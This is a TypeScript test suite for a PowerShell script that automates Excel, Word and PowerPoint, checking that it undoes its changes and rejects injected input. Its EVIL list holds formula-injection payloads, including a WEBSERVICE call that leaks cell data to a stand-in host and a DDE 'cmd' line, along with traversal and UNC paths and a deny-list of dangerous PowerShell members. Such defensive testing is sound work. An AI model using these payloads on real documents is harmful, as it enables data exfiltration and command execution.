/**
 * The office part of server/tools/os/host.ps1, run by a real PowerShell against a pretend Excel (pretend-excel.cs), Word and PowerPoint (pretend-paper.cs). It shows that the script does what it says, that nothing from outside becomes a formula, a member or a path, and that it takes its changes back.
 * It does not show how Microsoft's Excel answers: that is tests/windows/office-live.ts, on the laptop. Where there is no PowerShell 7 (PWSH=<file> names one), only the text of the script is checked.
 */
import assert from 'node:assert/strict';
import { execFileSync, spawn, type ChildProcess } from 'node:child_process';
import fs from 'node:fs';
import path from 'node:path';
import readline from 'node:readline';
import { after, before, test } from 'node:test';
import { tempDir } from '../helpers.ts';

const host = fs.readFileSync(path.join(import.meta.dirname, '../../server/tools/os/host.ps1'), 'utf8'), part = host.slice(host.indexOf('# office-begin'), host.indexOf('# office-end'));
const pwsh = ((): string | undefined => { for (const f of [process.env.PWSH, 'pwsh']) if (f) try { execFileSync(f, ['-NoProfile', '-Command', '1'], { stdio: 'ignore', timeout: 30_000 }); return f; } catch { /* the next */ } return undefined; })(), skip = pwsh ? false : 'needs PowerShell 7 (PWSH=<file>)';
type Said = { did: Record<string, any>[]; stop?: { at: number; code: string; say: string; left: boolean; raw?: boolean } }; // eslint-disable-line @typescript-eslint/no-explicit-any
type Out = { said: Said[]; cells: Record<string, string>; red: string[]; log: string[]; charts: { name: string; title: string; type: number; series: string[] }[]; hidden: number[]; rules: string[]; pages: string[]; frozen: number; fail?: string };
/** The letter as `text` with | for each end of a paragraph, its first looks per paragraph; the slides as the texts of their fields. */ type Paper = { said: Said[]; text: string; looks: string; entries: number; at: number; show: number; theme: number; slides: string[][]; notes: string[]; fail?: string };
let p: ChildProcess | undefined, next: ((l: string) => void) | undefined; const FOOD = [['Item', 'Price'], ['Rice', 60], ['Milk', 30], ['Tea', 250], ['Ghee', 600], ['Salt', 20]];
before(() => { if (!pwsh) return; const f = path.join(tempDir(), 'office.ps1'); fs.writeFileSync(f, part); p = spawn(pwsh, ['-NoProfile', '-File', path.join(import.meta.dirname, 'pretend.ps1'), f, path.join(import.meta.dirname, 'pretend-excel.cs'), path.join(import.meta.dirname, 'pretend-paper.cs')], { stdio: ['pipe', 'pipe', 'inherit'] }); readline.createInterface({ input: p.stdout! }).on('line', (l) => next?.(l)); });
after(() => { p?.kill(); });
/** Each entry of `ask` is a list of operations, or something that happens in between: {poke:[row, column, value]}, {editing:true}, {break:'sort'}, {fill:'A3:B3'}, {last:n} = takes back what the operation n of the answer before did. */
const play = async (ask: unknown[], rows: unknown[][] = FOOD): Promise<Out> => {
  const args = (ops: unknown): object => ({ app: 'excel', hwnd: 7, ops }), l = JSON.stringify({ rows, ask: ask.map((a) => (Array.isArray(a) ? args(a) : (a as { last?: number }).last !== undefined ? { last: (a as { last: number }).last, args: args([{ op: 'undo', id: 0 }]) } : a)) });
  const r = JSON.parse(await new Promise<string>((ok) => { next = ok; p!.stdin!.write(l + '\n'); })) as Out; assert.equal(r.fail, undefined); return r;
};
const paper = async (what: { letter: string } | { deck: true }, ask: unknown[]): Promise<Paper> => {
  const app = 'letter' in what ? { app: 'word', hwnd: 9 } : { app: 'powerpoint', hwnd: 11 }, l = JSON.stringify({ ...what, ask: ask.map((a) => (Array.isArray(a) ? { ...app, ops: a } : (a as { last?: number }).last !== undefined ? { ...(a as object), args: { ...app, ops: [{ op: 'undo', id: 0 }] } } : a)) });
  const r = JSON.parse(await new Promise<string>((ok) => { next = ok; p!.stdin!.write(l + '\n'); })) as Paper; assert.equal(r.fail, undefined); return r;
};
const SORT = { op: 'sort', area: [2, 1, 6, 2], by: 2, down: false }, SUM = { op: 'sum', fn: 'sum', col: 2, from: 2, to: 6, row: 7, label: 'Total', labelCol: 1 }, CHART = { op: 'chart', kind: 'column', labels: 1, values: [2], head: 1, from: 2, to: 6, right: 2, top: 1, title: 'Price by Item' };

test('the script itself: a closed list, for Windows PowerShell 5.1, and nothing in it that runs code from outside', () => {
  assert.match(host, /\nparam\(\[switch\]\$Office\)\n/); assert.ok(part.length > 5000); assert.doesNotMatch(part, /[^\x00-\x7f]/, 'PowerShell 5.1 reads this file in the old character set');
  for (const no of [/Invoke-Expression|\biex\b|Invoke-Command|\[scriptblock\]|\.Invoke\(|InvokeMember|Add-Member/i, /New-Object\s+-ComObject|CreateObject/i, /\.(Run|RunAuto\w*|Quit|OnTime|OnKey|SendMail|SendForReview|FollowHyperlink|DDEInitiate|DDEExecute|RegisterXLL|Kill|VBProject|VBE|AddIns|QueryTables|Connections|Password|Protect|Unprotect|Hyperlinks)\b/i, /Remove-Item|\bdel\b|\brm\b|Start-Process|Invoke-Web/i, /\$[\w.]+\.\$\w|\.\(\$|\."\$/, /\?\?|\?\.|&&|\|\|| -Parallel|ForEach-Object -|\?\s*:\s/]) assert.doesNotMatch(part.replace(/^Add-Type -TypeDefinition @'[\s\S]*?^'@/gm, '').replace(/#.*$/gm, '').replace(/ShowSettings\.Run\(\)/g, ''), no, String(no));
  for (const [cs] of part.matchAll(/^Add-Type -TypeDefinition @'[\s\S]*?^'@/gm)) assert.doesNotMatch(cs, /=>\s*[^;]*\bvar\s*\(|[(\s,+=]\$"|nameof\(|\?\.\w|out var /, 'C# 5 is all PowerShell 5.1 compiles');
});
test('one order: sorted with every row whole, a total by our own formula, a chart of the right cells', { skip }, async () => {
  const r = await play([[{ op: 'facts' }], [SORT, SUM, CHART]]), t = r.said[0]!.did[0]!.tables[0]; assert.deepEqual([t.head, t.from, t.to, t.cols.map((c: { name: string; kind: string }) => `${c.name}:${c.kind}`)], [1, 2, 6, ['Item:text', 'Price:number']]);
  assert.equal(r.said[1]!.stop, undefined); assert.deepEqual([r.cells.A2, r.cells.B2, r.cells.A6, r.cells.B6, r.cells.A7, r.cells.B7], ['Salt', '20', 'Ghee', '600', 'Total', '=SUM(B2:B6)']); assert.equal(r.said[1]!.did[1]!.value, 960); assert.deepEqual(r.charts, [{ name: 'Jarvis chart 1', title: 'Price by Item', type: 51, series: ["='Sheet1'!$B$1"] }]);
});
test('taken back one after the other, with the looks of the rows; not when the owner changed something since', { skip }, async () => {
  const all = await play([{ fill: 'A3:B3' }, [SORT, SUM, CHART], { last: 2 }]); assert.deepEqual(all.said[1]!.did.length, 1); assert.equal(all.charts.length, 0);
  const sort = await play([{ fill: 'A3:B3' }, [SORT], { last: 0 }]); assert.equal(sort.said[1]!.stop, undefined); assert.deepEqual([1, 2, 3, 4, 5, 6].map((i) => sort.cells[`A${i}`]), FOOD.map((x) => x[0])); assert.deepEqual(sort.red, ['A3', 'B3']); assert.ok(!Object.keys(sort.cells).some((k) => k.startsWith('C')), 'the helping column is gone');
  const sum = await play([[SUM], { last: 0 }]); assert.ok(!('A7' in sum.cells) && !('B7' in sum.cells)); const own = await play([[SORT], { poke: [3, 1, 'Mine'] }, { last: 0 }]); assert.equal(own.said[1]!.stop?.code, 'changed'); assert.equal(own.cells.A3, 'Mine'); const own2 = await play([[SUM], { poke: [7, 2, 5] }, { last: 0 }]); assert.equal(own2.said[1]!.stop?.code, 'changed'); assert.equal(own2.cells.B7, '5');
  const full = [['a', 'n', 'x'], ['b', 2, 'x'], ['a', 1, 'x'], ['c', 3, 'x']], tight = await play([[{ op: 'sort', area: [2, 1, 4, 2], by: 2, down: false }], { last: 0 }], full); assert.equal(tight.said[1]!.stop, undefined); assert.deepEqual([tight.cells.A2, tight.cells.A3], ['b', 'a']); assert.equal((await play([{ fill: 'A3:B3' }, [{ op: 'sort', area: [2, 1, 4, 2], by: 2, down: false }]], full)).said[0]!.stop?.code, 'noundo', 'no free column beside it, and rows that look different');
});
test('a cell being edited, a wrong window, a full cell: nothing is touched, and it says which', { skip }, async () => {
  const busy = await play([{ editing: true }, [SORT]]); assert.deepEqual([busy.said[0]!.stop?.code, busy.said[0]!.stop?.at, busy.said[0]!.stop?.left], ['busy', 0, false]); assert.equal(busy.cells.A2, 'Rice');
  const full = await play([{ poke: [7, 2, 'mine'] }, [SUM]]); assert.equal(full.said[0]!.stop?.code, 'full'); assert.equal(full.cells.B7, 'mine'); assert.equal((await play([{ protect: true }, [SUM]])).said[0]!.stop?.code, 'cannot');
  const loose = await play([{ poke: [3, 2, "'30"] }, [SUM]]); assert.match(loose.said[0]!.stop!.say, /1 of those cells hold a number as text/); assert.ok(!('B7' in loose.cells));
});
test('what goes wrong half way is seen and taken back', { skip }, async () => {
  for (const b of ['sort', 'lost']) { const r = await play([{ break: b }, [SORT]]); assert.deepEqual([r.said[0]!.stop?.code, r.said[0]!.stop?.left], ['check', false], b); assert.deepEqual([r.cells.A2, r.cells.B2, r.cells.A6], ['Rice', '60', 'Salt'], b); }
  const sum = await play([{ break: 'sum' }, [SUM]]); assert.deepEqual([sum.said[0]!.stop?.code, sum.said[0]!.stop?.left], ['check', false]); assert.ok(!('B7' in sum.cells) && !('A7' in sum.cells)); const c = await play([{ break: 'chart' }, [SORT, CHART]]); assert.deepEqual([c.said[0]!.did.length, c.said[0]!.stop?.at, c.said[0]!.stop?.left, c.charts.length], [1, 1, false, 0]);
});
test('a total under a real Excel table stays outside it', { skip }, async () => { const r = await play([{ list: 'A1:B6' }, [SUM]]); assert.equal(r.said[0]!.stop, undefined, r.said[0]!.stop?.say); assert.equal(r.cells.B7, '=SUM(B2:B6)'); });

const COLUMN = { op: 'column', make: 'percent', of: 2, by: 18, col: 3, from: 2, to: 6, name: 'Tax' }, DRESS = { op: 'dress', area: [1, 1, 1, 2], bold: true, fill: '#1F4E9E', format: 'rupees' }, FILTER = { op: 'filter', area: [1, 1, 6, 2], by: 2, test: 'over', value: 50 }, RULE = { op: 'rule', area: [2, 2, 6, 2], test: 'over', value: 200, fill: '#FFC7CE', colour: '#9C0006' }, PAGE = { op: 'page', name: 'July' }, TELL = { op: 'tell', fn: 'max', col: 2, from: 2, to: 6, labels: 1 };
test('a table, a column, looks, filter, header, colours, a new sheet, and all of it taken back', { skip }, async () => {
  const r = await play([[{ op: 'put', r: 9, c: 1, rows: [['Name', 'No'], ['=1+1', 5], ['1-2', 7]], head: true }, COLUMN, DRESS, { op: 'freeze', row: 1 }, RULE, TELL, { op: 'grid', area: [1, 1, 2, 3] }]]);
  assert.equal(r.said[0]!.stop, undefined, r.said[0]!.stop?.say); assert.equal(r.cells.A10, '=1+1'); assert.equal(r.cells.A11, '1-2'); assert.equal(r.cells.C3, '=B3*18/100'); assert.deepEqual(r.log, [2, 3, 4, 5, 6].map((n) => `formula =B${n}*18/100`)); assert.deepEqual(r.rules, ['5 =200']); assert.equal(r.frozen, 1); assert.equal(r.said[0]!.did[4]!.hits, 2); assert.equal(r.said[0]!.did[5]!.value, 600); assert.equal(r.said[0]!.did[5]!.who, 'Ghee'); assert.deepEqual(r.said[0]!.did[6]!.rows, [['Item', 'Price', 'Tax'], ['Rice', '60', '10.8']]);
  const back = await play([[COLUMN], { last: 0 }]); assert.equal(back.said[1]!.stop, undefined); assert.equal(back.cells.C3, undefined); assert.equal(back.cells.C1, undefined);
  for (const [op, of] of [[RULE, 'rules'], [FILTER, 'hidden']] as const) { const r = await play([[op], { last: 0 }]); assert.equal(r.said[1]!.stop, undefined, r.said[1]!.stop?.say); assert.deepEqual(r[of], []); }
  const f = await play([[FILTER]]); assert.deepEqual(f.hidden, [3, 6]); assert.equal(f.said[0]!.did[0]!.rows, 3); const bad = await play([{ break: 'filter' }, [FILTER]]); assert.equal(bad.said[0]!.stop?.code, 'check'); assert.deepEqual(bad.hidden, [], 'what went wrong is taken back');
  const p = await play([[PAGE], { last: 0 }]); assert.deepEqual(p.pages, ['Sheet1']); assert.deepEqual((await play([[PAGE]])).pages, ['Sheet1', 'July']);
  const full = await play([[{ op: 'put', r: 2, c: 1, rows: [['x']] }], [{ op: 'put', r: 2, c: 1, rows: [['x']], over: true }], { last: 0 }]); assert.equal(full.said[0]!.stop?.code, 'full'); assert.equal(full.said[1]!.stop, undefined); assert.equal(full.cells.A2, 'Rice');
});
test('Word: words at the end, a figure into its sentence, looks, a word replaced, a table; one step each in Word\'s own list', { skip }, async () => {
  const L = 'Dear Ravi the whole trip costs.', r = await paper({ letter: L }, [[{ op: 'slip', text: ' 960', back: 1, take: 0, was: 'trip costs', bold: true }, { op: 'write', lines: [{ text: 'Costs', style: 'heading' }, { text: 'Milk', style: 'bullet' }, { text: '=1+1', style: 'plain' }] }, { op: 'swap', find: 'Ravi', put: 'Meera', n: 1 }, { op: 'dress', what: 'phrase', phrase: 'meera', bold: true, colour: '#C00000' }, { op: 'table', rows: [['Item', 'Price'], ['Rent', '12000']], head: true }]]);
  assert.equal(r.said[0]!.stop, undefined, r.said[0]!.stop?.say); assert.equal(r.text, 'Dear Meera the whole trip costs 960.|Costs|Milk|=1+1|Item|~Price|~|~Rent|~12000|~|~|');
  const back = await paper({ letter: L }, [[{ op: 'write', lines: [{ text: 'Costs', style: 'heading' }] }, { op: 'dress', what: 'title', size: 30 }], { last: 1 }, [{ op: 'facts' }]]); assert.equal(back.said[1]!.stop, undefined); assert.equal(back.looks, `${L}:11/-1|Costs:16/-2`); assert.equal(back.said[2]!.did[0]!.paragraphs, 2);
  const hand = await paper({ letter: L }, [[{ op: 'write', lines: [{ text: ' Yes', style: 'plain' }], on: true }], { hand: '!' }, { last: 0 }]); assert.equal(hand.said[1]!.stop?.code, 'changed'); assert.equal(hand.text, `${L} Yes!|`, 'the owner wrote there since');
  const lost = await paper({ letter: L }, [{ break: 'lose' }, [{ op: 'write', lines: [{ text: 'Hello there', style: 'plain' }] }]]); assert.equal(lost.said[0]!.stop?.code, 'check'); assert.equal(lost.said[0]!.stop!.left, false); assert.equal(lost.text, `${L}|`, 'taken back at once');
  assert.equal((await paper({ letter: L }, [{ break: 'record' }, [{ op: 'write', lines: [{ text: 'x', style: 'plain' }] }]])).said[0]!.stop?.code, 'noundo'); assert.equal((await paper({ letter: L }, [[{ op: 'slip', text: '5', back: 0, take: 0, was: 'other words' }]])).said[0]!.stop?.code, 'changed');
  assert.equal((await paper({ letter: 'Ravi and Ravine and ravi' }, [[{ op: 'seek', phrase: 'Ravi' }]])).said[0]!.did[0]!.n, 2, 'only whole words');
});
test('PowerPoint: slides, words, looks, table, notes, colours, the show, and back', { skip }, async () => {
  const r = await paper({ deck: true }, [[{ op: 'words', where: 'title', lines: ['Our trip'] }, { op: 'page', title: 'Costs', lines: ['Rent', 'Food'] }, { op: 'words', where: 'points', lines: ['Taxi'], add: true }, { op: 'dress', where: 'title', bold: true, size: 40 }, { op: 'table', rows: [['a', 'b'], ['c', 'd']] }, { op: 'notes', text: 'Thank you' }, { op: 'theme', look: 'blue' }, { op: 'show', how: 'start' }, { op: 'show', how: 'next' }, { op: 'show', how: 'next' }], [{ op: 'show', how: 'end' }]]);
  assert.equal(r.said[0]!.stop?.say, 'This is the last slide.'); assert.equal(r.show, 0); assert.deepEqual(r.slides, [['Title 1=Our trip', 'Subtitle 2='], ['Title 1=Costs', 'Content Placeholder 2=Rent|Food|Taxi', 'Table=']]); assert.deepEqual(r.notes, ['', 'Thank you']); assert.equal(r.theme, 0x9e4e1f); assert.equal(r.entries, 7);
  for (const op of [{ op: 'page', title: 'Costs' }, { op: 'words', where: 'title', lines: ['x'], over: true }, { op: 'dress', where: 'title', bold: true }, { op: 'table', rows: [['a']] }, { op: 'notes', text: 'x' }, { op: 'theme', look: 'dark' }, { op: 'twin' }]) { const b = await paper({ deck: true }, [{ hand: 'Mine' }, [op], { last: 0 }]); assert.equal(b.said[1]!.stop, undefined, `${op.op}: ${b.said[1]!.stop?.say}`); assert.deepEqual(b.slides, [['Title 1=Mine', 'Subtitle 2=']], op.op); assert.deepEqual(b.notes, ['']); assert.equal(b.theme, 400); }
  const T = { kind: 'title', x: 40, y: 30, w: 880, h: 60, text: 'Free', colour: '#112233' }, sheet = { op: 'sheet', back: '#F4EFE6', items: [{ kind: 'round', x: 40, y: 120, w: 200, h: 90, text: 'Query', fill: '#204060', colour: '#FFFFFF' }, { kind: 'arrow', x: 240, y: 165, x2: 300, y2: 165, colour: '#204060' }, { kind: 'text', x: 40, y: 260, w: 300, h: 90, text: 'one\ntwo', points: true }, { kind: 'table', x: 400, y: 120, w: 400, h: 100, rows: [['a', 'b'], ['c', 'd']], headFill: '#204060' }, T] };
  const drawn = await paper({ deck: true }, [{ hand: 'Mine' }, [sheet]]); assert.equal(drawn.said[0]!.stop, undefined, drawn.said[0]!.stop?.say); assert.equal(drawn.slides.length, 2); for (const w of ['=Query', '=Free', '=one|two']) assert.ok(drawn.slides[1]!.some((x) => x.replace(/\r/g, '\n').endsWith(w)), `${w}: ${JSON.stringify(drawn.slides[1])}`);
  const instead = await paper({ deck: true }, [[{ ...sheet, at: 1 }]]); assert.equal(instead.said[0]!.stop, undefined, instead.said[0]!.stop?.say); assert.equal(instead.slides.length, 1, 'instead of the old one'); const undone = await paper({ deck: true }, [{ hand: 'Mine' }, [sheet], { last: 0 }]); assert.deepEqual(undone.slides, [['Title 1=Mine', 'Subtitle 2=']]);
  for (const q of [{ ...T, colour: 'red' }, { kind: 'macro', x: 1, y: 1 }, { kind: 'picture', x: 1, y: 1, w: 9, h: 9, path: '\\\\host\\x.png' }]) { const b = await paper({ deck: true }, [{ hand: 'Mine' }, [{ ...sheet, at: 1, items: [T, q].slice(q.kind === 'title' ? 1 : 0) }]]); assert.equal(b.said[0]!.stop?.code, 'cannot'); assert.deepEqual(b.slides, [['Title 1=Mine', 'Subtitle 2=']], 'the old slide stays when the new one cannot be drawn'); }
  const full = await paper({ deck: true }, [{ hand: 'Mine' }, [{ op: 'words', where: 'title', lines: ['x'] }]]); assert.equal(full.said[0]!.stop?.code, 'full'); const lost = await paper({ deck: true }, [{ break: 'lose' }, [{ op: 'page', title: 'Costs' }]]); assert.equal(lost.said[0]!.stop?.code, 'check'); assert.equal(lost.slides.length, 1);
  const since = await paper({ deck: true }, [[{ op: 'page', title: 'Costs' }], { hand: 'Other' }, { last: 0 }]); assert.equal(since.said[1]!.stop?.code, 'changed'); assert.equal(since.slides.length, 2);
});
test('Word and PowerPoint: no value becomes a path of its own, a member or a sign with a meaning', { skip }, async () => {
  for (const file of ['\\\\server\\x\\a.docx', 'C:\\Users\\x\\..\\a.docx', 'http://x/a.docx', 'a.docx', 'C:\\x\\a.docm', 'C:\\x\\a.exe', 'C:\\x\\a.docx:s', 'C:\\x\\a|b.docx', { Quit: 1 }]) assert.ok((await paper({ letter: 'x' }, [[{ op: 'save', path: file }]])).said[0]!.stop, JSON.stringify(file));
  for (const file of ['\\\\server\\a.png', 'http://x/a.png', 'C:\\x\\..\\a.png', 'C:\\Windows\\win.ini', 'a.png']) assert.ok((await paper({ deck: true }, [[{ op: 'picture', path: file }]])).said[0]!.stop, file);
  for (const phrase of ['^p', '^#', '*', 'a\nb', '']) { const r = await paper({ letter: 'Dear 5 Ravi' }, [[{ op: 'seek', phrase }]]); assert.ok(r.said[0]!.stop || r.said[0]!.did[0]!.n === 0, phrase); } assert.equal((await paper({ letter: 'x' }, [[{ op: 'swap', find: 'x', put: 'a\nb', n: 1 }]])).said[0]!.stop?.code, 'cannot');
  for (const op of [{ op: 'write', lines: [{ text: 'x', style: 'Quit' }] }, { op: 'write', lines: [{ text: { Run: 1 }, style: 'plain' }] }, { op: 'dress', what: 'title', colour: 'red; calc' }, { op: 'dress', what: 'Delete', bold: true }, { op: 'Undo' }, { op: 'run' }]) assert.ok((await paper({ letter: 'Dear' }, [[op]])).said[0]!.stop, JSON.stringify(op));
  for (const op of [{ op: 'theme', look: 'Quit' }, { op: 'show', how: 'Exit' }, { op: 'show', how: 'to', to: '1' }, { op: 'words', where: 'Delete', lines: ['x'] }, { op: 'page', title: { a: 1 } }]) assert.ok((await paper({ deck: true }, [[op]])).said[0]!.stop, JSON.stringify(op));
});

const EVIL = ['=WEBSERVICE("http://x/?"&A1)', '=HYPERLINK("http://x","a")', "=cmd|'/c calc'!A1", '+1+1', '-2', '@SUM(A1)', "='[other.xlsx]S'!A1", '\t=1+1', '\n=1', 'B2:B6)+WEBSERVICE("x")', '$(calc)', "'); calc #", '\u0000=1'];
test('no value becomes a formula, a member or a place: every field of every operation', { skip }, async () => {
  const bases: Record<string, unknown>[] = [SORT, SUM, CHART, { op: 'undo', id: 1 }, COLUMN, DRESS, FILTER, RULE, PAGE, TELL, { op: 'read', r: 1, c: 1 }, { op: 'grid', area: [1, 1, 2, 2] }], ours = /^formula =(?:(SUM|AVERAGE|MAX|MIN|COUNT)\(B2:B6\)|B\d\*18\/100)$/, words = new Set(['label', 'title', 'name', 'value', 'down', 'strong', 'bold']);
  for (const v of EVIL) for (const b of bases) for (const k of Object.keys(b)) {
    const tries = [{ ...b, [k]: v }, { ...b, [k]: { Quit: 1 } }, ...(Array.isArray(b[k]) ? [{ ...b, [k]: (b[k] as unknown[]).map((x, i) => (i ? x : v)) }] : [])], r = await play(tries.map((t) => [t]));
    for (const [i, s] of r.said.entries()) if (!words.has(k) || (i && !['down', 'strong', 'bold'].includes(k))) assert.ok(s.stop, `${b.op as string}.${k} = ${JSON.stringify(tries[i]![k])}`); for (const l of r.log) assert.match(l, ours, `${b.op as string}.${k}`); assert.ok(r.charts.every((c) => !/^[=+@-]/.test(c.title)));
  }
  const label = await play([[{ ...SUM, label: '=1+1' }]]); assert.equal(label.cells.A7, '=1+1'); assert.deepEqual(label.log, ['formula =SUM(B2:B6)'], 'it is a text that looks like a formula');
  for (const op of ['Quit', 'run', 'facts ', 'SORT', 'excel sort', "sort' {", '']) assert.equal((await play([[{ ...SORT, op }]])).said[0]!.stop?.code, 'cannot', op);
});
test('a show begins at the first slide, whatever the deck itself says, and that wish of the deck stays; the good look goes back to the pattern it found', { skip }, async () => {
  const three = [{ op: 'page', title: 'Costs' }, { op: 'page', title: 'Budget' }], r = await paper({ deck: true }, [three, { range: 3 }, [{ op: 'show', how: 'start' }], [{ op: 'show', how: 'next' }], [{ op: 'show', how: 'end' }]]) as Paper & { range: number; saved: number; master: string };
  assert.deepEqual(r.said.slice(1).map((a) => (a.did[0] as { at: number }).at), [1, 2, 0]); assert.equal(r.range, 2); assert.equal(r.saved, -1);
  const plain = await paper({ deck: true }, []) as typeof r, blue = await paper({ deck: true }, [[{ op: 'theme', look: 'blue' }], [{ op: 'theme', look: 'green' }]]) as typeof r, back = await paper({ deck: true }, [[{ op: 'theme', look: 'blue' }], { last: 0 }]) as typeof r;
  assert.equal(blue.master, '3 0:14,14 -1:', 'one bar and one line, not two'); assert.equal(back.master, plain.master); assert.equal(back.theme, plain.theme);
});
test('a picture of the owner by its place as Windows writes it; one that is gone is told apart from one of another form', { skip }, async () => {
  const dir = tempDir(); fs.mkdirSync(path.join(dir, 'Users', 'Sam', 'My Pictures'), { recursive: true }); fs.writeFileSync(path.join(dir, 'Users', 'Sam', 'My Pictures', 'beach (1).PNG'), 'x');
  const home = process.platform === 'win32' ? path.join(dir, 'Users') : 'C:\\Users'; // Windows has a real drive C
  const put = async (file: string): Promise<string> => { const r = await paper({ deck: true, drive: dir } as never, [[{ op: 'picture', path: file }]]), s = r.said[0]!; return s.stop?.say ?? r.slides[0]!.join(); };
  assert.match(await put(`${home}\\Sam\\My Pictures\\beach (1).PNG`), /Picture=/); assert.match(await put(`${home}\\Sam\\My Pictures\\gone.png`), /do not find that picture/); assert.match(await put('C:\\Users\\Sam/My Pictures/beach (1).PNG'), /not a picture I can put in/); fs.rmSync(dir, { recursive: true });
});
test('the answer goes out as deep as it is: names and kinds of columns arrive as such', { skip }, async () => { // laptop, 28 Dec 2026: every column came as "System.Collections.Generic.Dictionary", so no table order ever worked in the real Excel
  const deep = (v: unknown): number => (v && typeof v === 'object' ? 1 + Math.max(0, ...Object.values(v).map(deep)) : 0), said = (await play([[SUM, { op: 'facts' }]])).said[0]!, sent = { id: 1, ok: true, value: said };
  const max = Number(/value = \$r \} \| ConvertTo-Json -Depth (\d+)/.exec(host)?.[1]); assert.ok(said.did[1]!.tables[0].feet.length, 'a total stands there, the deepest part'); assert.ok(max >= deep(sent), `${max} for ${deep(sent)}`);
});
